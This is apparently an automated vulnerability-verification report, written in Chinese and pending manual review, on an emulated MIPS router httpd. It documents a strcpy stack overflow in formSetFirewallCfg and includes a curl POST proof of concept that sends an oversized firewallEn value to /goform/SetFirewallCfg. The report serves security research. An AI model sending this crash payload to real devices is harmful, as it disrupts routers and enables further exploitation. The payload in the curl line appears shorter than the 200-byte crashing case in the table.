# 动态验证（待人工复核）

- 目标：`/home/vboxuser/ac20-rootfs-clean-20261228e/bin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全；
> `auth-required` 表示被登录页/401/403 挡住，请求没进入业务 handler。

## 链 0 · `formSetFirewallCfg` → strcpy[bof]

- 结论：**动态崩溃**
- 源：websGetVar(firewallEn) · via `s` · 端点 `SetFirewallCfg`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `firewallEn` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `firewallEn` = `AAAAAAAAAAAAAA…（200B）` | 崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/SetFirewallCfg" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "firewallEn=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

